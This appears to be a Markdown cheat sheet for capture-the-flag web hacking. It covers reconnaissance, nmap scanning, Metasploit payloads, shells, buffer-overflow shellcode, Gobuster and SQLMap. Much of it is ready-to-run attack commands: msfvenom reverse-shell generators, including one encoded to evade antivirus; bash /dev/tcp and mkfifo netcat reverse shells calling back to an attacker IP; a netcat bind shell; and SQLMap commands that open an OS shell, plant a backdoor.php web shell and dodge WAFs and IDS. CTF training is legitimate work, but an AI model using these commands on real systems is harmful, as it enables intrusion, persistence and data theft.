# Web Hacking

Recon, scanning, payloads, shells, buffer overflows, Gobuster and SQLMap for web targets.

## Five Stages of Web Hacking

```
    * Reconnaissance
    * Scanning and Enumeration
    * Gaining Access
    * Maintaining Access
    * Covering Tracks
```

---

## 🛰️ Enumeration and Reconnaissance Tools

Recon is critical in CTFs. Use these tools to gather intelligence before exploiting.

---

### 🔎 Passive Reconnaissance

- **Whois, Nslookup, Dig, Dnsrecon** – Basic DNS and domain info.
- **Google Dorking (Google Fu)** – Discover exposed files or directories:
  - `site:<target.com> ext:log`
  - `intitle:index.of "backup"`

---

### 🌐 Subdomain & Certificate Enumeration

- [**Sublist3r**](https://github.com/aboul3la/Sublist3r) – Fast subdomain discovery:

  ```bash
  sublist3r -d target.com
  ```

- [**crt.sh**](https://crt.sh) – Public SSL certificate transparency logs.
- [**Amass**](https://github.com/owasp-amass/amass) – Extensive subdomain and DNS enumeration.

---

### 📧 Email & Breach Lookup

- [**Hunter.io**](https://hunter.io) – Discover associated emails.
- [**HaveIBeenPwned**](https://haveibeenpwned.com/) – Check email breach exposure.
- [Clear Text Password Dataset](https://github.com/philipperemy/tensorflow-1.4-billion-password-analysis) – Build realistic password lists.

---

### 🧠 Fingerprinting and Tech Stack

- **Wappalyzer**, **WhatWeb**, **BuiltWith** – Identify backend tech, CMS, or frameworks.
- **Nmap** – Version detection and port scanning.
- **Netcat** – Basic banner grabbing or listener setup.

---

### 🔐 Headers, Files, and Hidden Paths

- [**SecurityHeaders**](https://securityheaders.com/) – Scan HTTP headers for misconfigurations.
- **OWASP ZAP Proxy** – Crawl and extract hidden files or admin paths.
- **Burp Suite** – Spider, Repeater, Intruder for thorough recon.

---

### 🕵️‍♀️ Information Harvesting from Search Engines

```bash
theharvester -d microsoft.com -l 200 -g -b google
```

- Use `-b all` for multiengine scraping.
- Target emails, domains, subdomains, hosts, employee names.

---

## 🎯 Pro Tips for CTFs:

- Always run recon in **parallel threads** (subdomains, certs, emails, etc.).
- Use findings to create a **custom wordlist** for bruteforce (e.g., via `cewl`, `crunch`).
- Pivot findings into active attacks — open ports, login panels, emails, and misconfigs often lead to the first foothold.

## Scanning

Ping Sweep a network.

```
> $ nmap -sn <NETWORK>
```

SYN Scan with Speed of 4 and port of common 1000 TCP.

```
> $ nmap -T4 <NETWORK>
```

All Port scan with All Scanning including OS, Version, Script and Traceroute.

```
> $ nmap -T4 -A -p- <NETWORK>
```

To scan for UDP Ports (Dont scan all scans, as it takes lot of time).

```
> $ nmap -sU -T4 <NETWORK>
```

---

## 💣 Payloads

Payloads are code executed on the target after exploitation. In Metasploit, they’re categorized as **Staged** and **Non-Staged**.

---

### 🧱 Non-Staged Payload (Single Payload)

```bash
windows/meterpreter_reverse_tcp
```

- Sends the **entire payload at once**.
- Easier to detect but **simpler** to use.
- More reliable in **unstable networks**.

---

### 🧩 Staged Payload (Modular/Two-Step)

```bash
windows/meterpreter/reverse_tcp
```

- Sends a **small stager first**, then downloads the full payload.
- Smaller footprint during delivery, useful for **evading filters**.
- **More stealthy**, but may break in flaky connections.

---

## 🎯 Pro Tips for CTFs:

- Use **`msfvenom`** to generate standalone payloads:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe > shell.exe
```

- For web shell upload:

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=4444 -f raw > shell.php
```

- Use **`multi/handler`** in Metasploit to catch the shell:

```bash
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST <your_ip>
set LPORT 4444
run
```

- Encode payloads to evade AV:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -e x86/shikata_ga_nai -f exe > shell.exe
```

---

## 🐚 Shells

Shells are essential for post-exploitation access. They can be **Bind Shells** or **Reverse Shells**, depending on which side initiates the connection.

---

### 🔗 Bind Shell

Target listens, and attacker connects **in**.

1️⃣ **On Target (create shell):**

```bash
nc -lvp <PORT> -e /bin/bash
```

2️⃣ **On Attacker (connect to shell):**

```bash
nc <TARGET_IP> <PORT>
```

---

### 🔁 Reverse Shell

Attacker listens, and target connects **back**.

1️⃣ **On Attacker (listen):**

```bash
nc -lvp 9001
```

2️⃣ **On Target (trigger shell):**

```bash
bash -c 'bash -i &> /dev/tcp/<ATTACKER_IP>/9001 0>&1'
```

---

### 🧪 Perl Reverse Shell (Common in CTFs)

```bash
perl -MIO -e '$p=fork;exit if $p;...'
```

- Use it when you gain command execution via web.
- Swap in your IP and port.
- Stable but easily detectable—upgrade shell after.

---

## 🧼 Shell Upgrade Tips

If you get a basic shell, upgrade it:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

And make it interactive:

```bash
CTRL+Z
stty raw -echo; fg
reset
export TERM=xterm
```

---

## 🎯 Pro Tips for CTFs:

- **Always try multiple shell methods:** Bash, Python, Perl, PHP, Socat.
- **Use `rlwrap` or `script` to wrap Netcat** for history/navigation.
- **Some machines block Netcat**—use `socat` or `mkfifo` shell:

```bash
mkfifo /tmp/f; /bin/sh -i < /tmp/f 2>&1 | nc <ATTACKER_IP> <PORT> > /tmp/f
```

- **Check cron jobs or file uploads for persistence** using reverse shells.

---

## 💥 Buffer Overflow

Buffer overflow exploits can be used to execute arbitrary code, often giving shell access. One key step is injecting shellcode into the program's memory.

---

### 🛠️ Generate Shellcode with `pwntools` (Python)

Quick shellcode to spawn `/bin/sh`:

```bash
python -c "import pwn; print(pwn.asm(pwn.shellcraft.linux.sh()))"
```

---

### 🔁 Pipe Shellcode into Vulnerable Binary

```bash
(python -c "import pwn; print(pwn.asm(pwn.shellcraft.linux.sh()))"; cat) | ./vuln
```

- Combines shellcode and standard input to exploit buffer in real time.
- `cat` keeps the session alive after payload injection.

---

## 🎯 Pro Tips for CTFs:

- **Set architecture** for shellcode:

```python
context.arch = 'amd64'  # or 'i386'
```

- **Debug with GDB:**

```bash
gdb ./vuln
```

- **Use pattern generation to find offset:**

```bash
pwn cyclic 100
pwn cyclic -l <crash_value>
```

- **Attach `pwntools` debugger**:

```python
p = gdb.debug("./vuln", gdbscript="b *main\ncontinue")
```

- **Use `ROPgadget` to find useful instructions** for ret2libc or ROP chaining.

---

## 🚪 Gobuster – Directory & File Enumeration

Gobuster is a fast, flexible tool used to brute-force directories, files, and virtual hosts on web servers—critical for discovering hidden content during CTFs.

---

### 🔍 Basic Directory Enumeration

```bash
gobuster dir -u http://<IP_ADDRESS> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

- Use default extensions or combine with `-x php,txt,bak` for better results.

---

### 🍪 With Cookies (Authenticated Enumeration)

```bash
gobuster dir -u http://<IP_ADDRESS> \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x php -c PHPSESSID=<COOKIE_VALUE>
```

- Useful when login is required or access is session-based.

---

## 🎯 Pro Tips for CTFs:

- **Target file extensions**:

```bash
-x php,html,txt,bak,zip
```

- **Change status code filters** to include redirects, forbidden, etc.:

```bash
--status-codes 200,204,301,302,307,401,403
```

- **Recursive brute-force** (manually explore found directories).
- **Use smaller wordlists for initial scan**, then refine:
  - `/usr/share/wordlists/dirb/common.txt`
  - `/usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt`

- **Add user-agent to evade simple WAFs:**

```bash
--user-agent "Mozilla/5.0"
```

- **Scan HTTPS URLs** with `-k` to ignore SSL validation (CTFs often use self-signed certs):

```bash
gobuster dir -k -u https://<IP_ADDRESS> -w ...
```

- **Don't miss hidden admin or upload portals** like:
  - `/admin`, `/upload`, `/debug`, `/backup`

---

## 🧬 SQLMap – SQL Injection Automation

SQLMap automates the detection and exploitation of SQL injection flaws. In CTFs, it’s a fast way to extract databases, users, tables, and even get shells.

---

### 🔁 Capturing HTTP Request via Burp Suite

1. Intercept a vulnerable POST request:

```
POST / HTTP/1.1
Host: <IP_ADDRESS>
...
search=help
```

1. **Right-click → Save to File** (e.g., `search.req`)

---

### 🚀 Running SQLMap on the Captured Request

```bash
sqlmap -r search.req --batch --force-ssl
```

- `-r`: Use raw HTTP request file.
- `--batch`: Run without interactive prompts.
- `--force-ssl`: Useful for HTTPS endpoints.

---

## 🎯 Pro Tips for CTFs:

- **Extract full DB structure:**

```bash
sqlmap -r search.req --dbs
sqlmap -r search.req -D <db_name> --tables
sqlmap -r search.req -D <db_name> -T <table_name> --dump
```

- **Enumerate current DB, user, and version:**

```bash
sqlmap -r search.req --current-db
sqlmap -r search.req --current-user
sqlmap -r search.req --banner
```

- **OS Shell or File Write:**

```bash
sqlmap -r search.req --os-shell
sqlmap -r search.req --file-write=backdoor.php --file-dest=/var/www/html/backdoor.php
```

- **Test specific parameter (if request has multiple):**

```bash
sqlmap -r search.req -p search
```

- **Bypass WAFs:**

```bash
--tamper=space2comment,randomcase
```

- **Use cookies (if session required):**

```bash
sqlmap -r search.req --cookie="PHPSESSID=<COOKIE>"
```

- **Avoid IDS detection:**

```bash
--random-agent --delay=1 --threads=1
```
